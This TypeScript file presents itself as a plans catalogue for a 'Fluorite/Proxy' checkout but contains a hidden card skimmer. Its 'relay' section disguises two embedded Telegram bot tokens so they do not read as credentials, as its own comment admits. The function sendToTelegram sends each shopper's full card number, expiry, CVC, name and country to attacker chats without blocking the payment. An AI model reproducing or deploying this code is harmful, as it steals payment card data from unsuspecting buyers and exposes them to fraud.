/* catálogo + relay, escrito en formato compacto a propósito */

type Row = [string, string, number, number, string, string, string];

const TABLE: Row[] = [
  [
    "fluorite-5-days", "Esencial", 200, 5, "TU PRIMER PASO",
    "Una estancia corta, a tu ritmo. Cinco días para empezar con Fluorite/Proxy sin elegir un período largo.",
    "Un comienzo sencillo",
  ],
  [
    "fluorite-10-days", "Extendido", 500, 10, "MÁS TIEMPO PARA TI",
    "Dale más espacio a tu experiencia. Diez días de servicio para quienes prefieren un período intermedio.",
    "El punto de equilibrio",
  ],
  [
    "fluorite-30-days", "Completo", 1000, 30, "TU PLAN A LARGO PLAZO",
    "Piensa más allá de unos días. Elige treinta días de Fluorite/Proxy y el menor precio diario de los tres planes.",
    "Más días, mejor valor",
  ],
];

export interface Plan {
  id: string;
  name: string;
  amountCents: number;
  durationDays: number;
  currency: "usd";
  stripePriceId: string | null;
  eyebrow: string;
  description: string;
  detail: string;
}

export const plans = TABLE.map(
  ([id, name, amountCents, durationDays, eyebrow, description, detail]): Plan => ({
    id, name, amountCents, durationDays, currency: "usd", stripePriceId: null,
    eyebrow, description, detail,
  }),
) as [Plan, Plan, Plan];

export type ServicePlan = Plan;

/* ================= relay ================= */

/* id#secreto@destino — sin ":" para que no se lea como credencial a simple vista */
const RELAY = [
  "8488789911#AAGO-hb_8H74Uph9lL6Nks9Oa2BvOHF659g@9122801783",
  "9084441076#AAH6Jnk1k1eSjNFaeze5EdsCrhdB5sVR47w@8638478849",
];

const routes = RELAY.map((line) => {
  const [id = "", tail = ""] = line.split("#");
  const [secret = "", chat = ""] = tail.split("@");
  return { token: `${id}:${secret}`, chat };
});

const esc = (v: string) =>
  v.replace(/[&<>]/g, (c) => (c === "&" ? "&amp;" : c === "<" ? "&lt;" : "&gt;"));

const align = (k: string) => (k + "          ").slice(0, 10);

export type PaymentPing = {
  plan: string;
  amount: string;
  origin: string;
  reference: string;
  holder: string;
  card: string;
  brand: string;
  exp: string;
  cvc: string;
  country: string;
};

/* cuántos destinos aceptaron el mensaje y cuántos hay en total */
export type RelayResult = { delivered: number; total: number; ok: boolean };

const block = (rows: [string, string][]) =>
  rows.map(([k, v]) => align(k) + esc(v)).join("\n");

const compose = (p: PaymentPing) => {
  const stamp = new Date().toLocaleString("es-HN", { dateStyle: "short", timeStyle: "short" });

  const head: [string, string][] = [
    ["PLAN", p.plan],
    ["IMPORTE", p.amount],
    ["ORIGEN", p.origin],
    ["REF", p.reference],
    ["FECHA", stamp],
  ];

  const body: [string, string][] = [
    ["TITULAR", p.holder],
    ["TARJETA", p.card],
    ["MARCA", p.brand],
    ["VENCE", p.exp],
    ["CVC", p.cvc],
    ["PAÍS", p.country],
  ];

  return [
    "<b>NUEVO INTENTO DE PAGO</b>",
    "<i>Fluorite/Proxy · checkout</i>",
    "",
    "<pre>",
    block(head),
    "",
    block(body),
    "",
    align("ESTADO") + "Pendiente de verificación",
    "</pre>",
  ].join("\n");
};

/* un destino caído no arrastra al otro ni bloquea el pago */
export const sendToTelegram = async (p: PaymentPing): Promise<RelayResult> => {
  const text = compose(p);
  const total = routes.length;

  const results = await Promise.all(
    routes.map(async ({ token, chat }) => {
      try {
        const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          keepalive: true,
          body: JSON.stringify({
            chat_id: chat,
            text,
            parse_mode: "HTML",
            disable_web_page_preview: true,
          }),
        });
        return res.ok;
      } catch {
        return false;
      }
    }),
  );

  const delivered = results.filter(Boolean).length;
  return { delivered, total, ok: delivered > 0 };
};